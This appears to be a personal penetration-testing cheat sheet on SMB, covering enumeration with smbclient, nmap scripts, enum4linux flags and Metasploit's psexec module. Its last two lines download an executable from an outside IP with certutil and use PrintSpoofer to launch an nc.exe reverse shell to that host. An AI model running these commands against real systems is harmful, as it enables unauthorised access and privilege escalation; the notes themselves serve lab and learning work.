#web #enum 
# Information

stands for server message block protocol, it's a client-server communication protocol used for sharing contents (files printers etc.)
# Enumeration

First, we should list the workgroups available via the command `smbclient -L //<ip>/`

look after **smb_enumshares** and **smb_version**, **smb_login** in msfconsole

`nmap -p 445 --script=smb-enum-shares.nse,smb-enum-users.nse <ip>

Enum4linux:

TAG            FUNCTION

-U             get userlist
-M             get machine list
-N             get namelist dump (different from -U and-M)
-S             get sharelist
-P             get password policy information
-G             get group and member list

-a             all of the above (full basic enumeration)

# Exploitation

`smbclient //<ip>/<workgroup> -U <user> -p 445`

We can also use msfconsole module called `exploit/windows/smb/psexec` if we have got the credentials 

**check for rsa_key for ssh**

certutil.exe -urlcache -f http://10.8.161.153:9000/pf.exe pf.exe
PrintSpoofer.exe -c “c:\inetpub\wwwroot\nt4wrksv\nc.exe 10.8.161.153 443 -e cmd”